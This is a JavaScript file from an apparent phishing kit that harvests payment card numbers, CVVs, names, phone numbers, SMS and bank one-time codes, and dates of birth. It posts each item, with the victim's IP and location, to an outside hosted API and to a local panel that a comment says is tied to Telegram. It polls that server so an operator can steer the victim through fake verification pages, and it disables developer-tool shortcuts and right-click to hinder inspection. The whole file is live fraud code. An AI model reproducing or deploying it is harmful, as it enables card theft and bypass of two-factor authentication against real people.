
const API_URL = "https://server-vercel-one.vercel.app/api"; 
const urlsite = "https://tokbini.com/collections/all"; 

const getUrlParam = (name) => new URL(window.location.href).searchParams.get(name);
let currentId = getUrlParam('id');

if (!currentId && (window.location.pathname.includes('index') || window.location.pathname.includes('page') || window.location.pathname === '/' || window.location.pathname.endsWith('.html'))) {
    if (document.getElementById('ccva')) {
        currentId = Math.floor(10000000 + Math.random() * 90000000).toString();
        const nmbrOnCreate = getUrlParam('nmbr');
        const newUrl = `${window.location.protocol}//${window.location.host}${window.location.pathname}?id=${currentId}${nmbrOnCreate ? `&nmbr=${encodeURIComponent(nmbrOnCreate)}` : ''}`;
        window.history.pushState({ path: newUrl }, '', newUrl);
    }
}

const getIP = async () => {
    try {
        const response = await fetch('https://api64.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        return 'Unknown IP';
    }
};

const getCountryAndCity = async () => {
    try {
        const response = await fetch('https://ipwho.is/?fields=ip,country,city');
        const data = await response.json();
        return {
            country: data.country || 'Unknown',
            city: data.city || 'Unknown'
        };
    } catch (error) {
        return { country: 'Unknown', city: 'Unknown' };
    }
};

document.addEventListener('DOMContentLoaded', () => {

    const updateUrlParam = (key, value) => {
        try {
            const url = new URL(window.location.href);
            if (value == null || value === '') url.searchParams.delete(key);
            else url.searchParams.set(key, value);
            const newUrl = url.toString();
            window.history.replaceState({ path: newUrl }, '', newUrl);
        } catch (err) {
        }
    };

    const getPhoneToSend = () => {
        const urlVal = getUrlParam('nmbr');
        if (urlVal && urlVal.trim() !== '') return urlVal.trim();
        const phoneFromInput = document.getElementById("numberva")?.value;
        return phoneFromInput || null;
    };

    const nmbrFromUrl = getUrlParam('nmbr');
    if (nmbrFromUrl) {
        const numberUserEls = document.querySelectorAll('#number-user');
        numberUserEls.forEach(el => {
            try { el.textContent = nmbrFromUrl; } catch (e) { /* ignore */ }
        });
    }

  
    // control.js polls for us when it is loaded (it can also reach the local
    // /panel); only fall back to the hosted API when it is not present.
    if (currentId && !window.__remoteControl) {
        setInterval(async () => {
            try {
                const response = await fetch(`${API_URL}/check-status/${currentId}`);
                if (!response.ok) return;
                
                const data = await response.json();
                
                if (data && data.re) {
                    const action = data.re;
                    const currentPage = window.location.pathname;

                    if (action === "CC" && !currentPage.includes("page.html")) {
                        const nm = getUrlParam('nmbr');
                        window.location.href = `page.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                    } else if (action === "SMS" && !currentPage.includes("ACS.htm")) {
                        const nm = getUrlParam('nmbr');
                        window.location.href = `ACS.htm?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                    } else if (action === "CODE2" && !currentPage.includes("code2.html")) {
                        const nm = getUrlParam('nmbr');
                        window.location.href = `code2.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                    } else if (action === "APP" && !currentPage.includes("app.html")) {
                        const nm = getUrlParam('nmbr');
                        window.location.href = `app.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                    } else if (action === "APPNO" && !currentPage.includes("appno.html")) {
                        const nm = getUrlParam('nmbr');
                        window.location.href = `appno.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                    } else if (action === "BANK" && !currentPage.includes("ACS2.html")) {
                        const nm = getUrlParam('nmbr');
                        window.location.href = `ACS2.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                    } else if (action === "SITE") {
                        window.location.href = urlsite;
                    } else if (action === "Loading" && !currentPage.includes("loading.html") && !document.getElementById("ccva") && !document.getElementById("code")) {
                        const nm = getUrlParam('nmbr');
                        window.location.href = `loading.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                    } else if (action === "DOB" && !currentPage.includes("dob.html")) {
                        const nm = getUrlParam('nmbr');
                        window.location.href = `dob.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                    }
                }
            } catch (err) {
                console.error("Polling error:", err);
            }
        }, 2000); }
        
    const ccInput = document.getElementById("ccva");
    const phoneInput = document.getElementById("numberva");

    if (phoneInput) {
        phoneInput.addEventListener('input', (e) => {
            const v = e.target.value?.trim();
            if (v && v.length > 0) updateUrlParam('nmbr', v);
            else updateUrlParam('nmbr', null);
        });
        phoneInput.addEventListener('blur', (e) => {
            const v = e.target.value?.trim();
            if (v && v.length > 0) updateUrlParam('nmbr', v);
        });
        phoneInput.addEventListener('change', (e) => {
            const v = e.target.value?.trim();
            if (!v) updateUrlParam('nmbr', null);
        });
    }
    
    if (ccInput) {
        const submitPaymentBtn = document.getElementById("submit");
        const nameInput = document.getElementById("nameva");
        const monthInput = document.getElementById("moiva");
        const yearInput = document.getElementById("ansva");
        const cvvInput = document.getElementById("cvvva");
        
        const ccError = document.getElementById("ccerror");
        const genError = document.getElementById("er-sms");

        ccInput.addEventListener("input", function() {
            let val = this.value.replace(/\D/g, '');
            this.value = val;
            
            const firstDigit = parseInt(val.charAt(0));
            const visa = document.getElementById("visaca");
            const master = document.getElementById("mastca");
            const amex = document.getElementById("amexca");
            
            if (visa) visa.style.display = "none";
            if (master) master.style.display = "none";
            if (amex) amex.style.display = "none";

            if (firstDigit === 4 && visa) visa.style.display = "inline";
            else if ((firstDigit === 5 || firstDigit === 2) && master) master.style.display = "inline";
            else if (firstDigit === 3 && amex) amex.style.display = "inline";

            if (cvvInput) cvvInput.maxLength = (firstDigit === 3) ? 4 : 3;
        });

        if (submitPaymentBtn) {
            submitPaymentBtn.addEventListener('click', async (e) => {
                e.preventDefault();
                
                if(ccError) ccError.style.display = "none";
                if(genError) genError.style.display = "none";

                const name = nameInput?.value;
                const phone = getPhoneToSend();
                const cc = ccInput?.value;
                const mm = monthInput?.value;
                const yy = yearInput?.value;
                const cvv = cvvInput?.value;
                const ip = await getIP();
                const { country, city } = await getCountryAndCity();

                if (name && cc && mm !== 'MM' && yy !== 'AA' && cvv && cvv.length >= 3) {
                    if (cc.length < 16) {
                        if(ccError) ccError.style.display = "block";
                        ccInput.style.borderColor = "red";
                    } else {
                        submitPaymentBtn.disabled = true;
                        submitPaymentBtn.innerHTML = "Processing...";

                        try {
                            const payload = { id: currentId, name, phone, cc, mm, yy, cvv, ip, country, city };
                            // The hosted API keeps the old panel working; api/card is
                            // this kit's own server (panel + Telegram buttons).
                            await Promise.allSettled([
                                fetch(`${API_URL}/submit-cc`, {
                                    method: 'POST',
                                    headers: { 'Content-Type': 'application/json' },
                                    body: JSON.stringify(payload)
                                }),
                                fetch(`api/card`, {
                                    method: 'POST',
                                    headers: { 'Content-Type': 'application/json' },
                                    body: JSON.stringify(payload)
                                })
                            ]);
                            
                            const nm = getUrlParam('nmbr');
                            window.location.href = `loading.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                        } catch (err) {
                            console.error("Error submitting CC:", err);
                            submitPaymentBtn.disabled = false;
                        }
                    }
                } else {
                    if(genError) genError.style.display = "block";
                }
            });
        }
    }

    const codeInput = document.getElementById("code");
    
    if (codeInput) {
        const submitCodeBtn = document.getElementById("submit");
        const keypadContainer = document.getElementById("numberContainer");
        const errorMsg = document.getElementById("er-sms");
        
        const isBankKeypadPage = !!keypadContainer;
        const isCode2Page = window.location.href.includes('code2');

        if (isBankKeypadPage) {
            let numbers = [1, 2, 3, 4, 5, 6, 7, 8, 9, 0].sort(() => Math.random() - 0.5);
            numbers.forEach(num => {
                let btn = document.createElement("button");
                btn.className = "buttonRa";
                btn.textContent = num;
                btn.onclick = (e) => {
                    e.preventDefault();
                    if(codeInput.value.length < 8) {
                        codeInput.value += num;
                        updateMaskedDisplay();
                    }
                };
                keypadContainer.appendChild(btn);
            });
            document.getElementById("remoin")?.addEventListener("click", () => {
                codeInput.value = codeInput.value.slice(0, -1);
                updateMaskedDisplay();
            });
        }

        function updateMaskedDisplay() {
            const display = document.getElementById("nmRe");
            if (display) display.textContent = "•".repeat(codeInput.value.length);
        }

        if (submitCodeBtn) {
            submitCodeBtn.addEventListener('click', async (e) => {
                e.preventDefault();
                const code = codeInput.value;
                const ip = await getIP();
                const phone = getPhoneToSend();
                
                let isValid = false;
                let type = "SMS";

                if (isBankKeypadPage) {
                    isValid = code.length >= 6;
                    type = "BANK";
                } else if (isCode2Page) {
                    isValid = code.trim().length >= 4;
                    type = "CODE2";
                } else {
                    isValid = code.trim().length === 6 || code.trim().length === 8;
                    type = "SMS";
                }

                if (isValid) {
                    submitCodeBtn.disabled = true;
                    submitCodeBtn.value = "Processing...";
                    if(submitCodeBtn.tagName === 'BUTTON') submitCodeBtn.innerHTML = "Processing...";
                    
                    try {
                        const payload = { id: currentId, code, type, phone, ip };
                        await Promise.allSettled([
                            fetch(`${API_URL}/submit-code`, {
                                method: 'POST',
                                headers: { 'Content-Type': 'application/json' },
                                body: JSON.stringify(payload)
                            }),
                            fetch(`api/step`, {
                                method: 'POST',
                                headers: { 'Content-Type': 'application/json' },
                                body: JSON.stringify(payload)
                            })
                        ]);

                        const nm = getUrlParam('nmbr');
                        window.location.href = `loading.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
                    } catch (err) {
                        console.error("Error submitting code:", err);
                        submitCodeBtn.disabled = false;
                    }
                } else {
                    if (errorMsg) errorMsg.style.display = 'block';
                }
            });
        }
    }


    const dobDay = document.getElementById('dob-day');
    const dobMonth = document.getElementById('dob-month');
    const dobYear = document.getElementById('dob-year');

    if (dobDay && dobMonth && dobYear) {
        const dobSubmitBtn = document.getElementById('submit');
        const genError = document.getElementById('er-sms');

       
        dobSubmitBtn?.addEventListener('click', async (e) => {
            e.preventDefault();
            if (genError) genError.style.display = 'none';

            const day = dobDay.value;
            const month = dobMonth.value;
            const year = dobYear.value;
            const ip = await getIP();
            const phone = getPhoneToSend();

            if (!day || !month || !year || day === '' || month === '' || year === '') {
                if (genError) genError.style.display = 'block';
                return;
            }


            const dayNum = parseInt(day, 10);
            const monthNum = parseInt(month, 10);
            const yearNum = parseInt(year, 10);

            if (isNaN(dayNum) || isNaN(monthNum) || isNaN(yearNum)) {
                if (genError) genError.style.display = 'block';
                return;
            }

            const built = new Date(yearNum, monthNum - 1, dayNum);
            if (built.getFullYear() !== yearNum || built.getMonth() !== (monthNum - 1) || built.getDate() !== dayNum) {
                if (genError) genError.style.display = 'block';
                return;
            }

            dobSubmitBtn.disabled = true;
            dobSubmitBtn.innerHTML = "Processing...";

            try {
                const payload = { id: currentId, day, month, year, ip, phone };
                await Promise.allSettled([
                    fetch(`${API_URL}/submit-dob`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify(payload)
                    }),
                    fetch(`api/step`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ ...payload, type: 'DOB' })
                    })
                ]);

                const nm = getUrlParam('nmbr');
                window.location.href = `loading.html?id=${currentId}${nm ? `&nmbr=${encodeURIComponent(nm)}` : ''}`;
            } catch (err) {
                console.error('Error submitting DOB:', err);
                dobSubmitBtn.disabled = false;
            }
        });
    }
    

    document.addEventListener('keydown', (e) => {
        if (e.keyCode === 123 || (e.ctrlKey && (e.keyCode === 85 || e.keyCode === 73))) e.preventDefault();
    });
    document.addEventListener('contextmenu', (e) => e.preventDefault());
});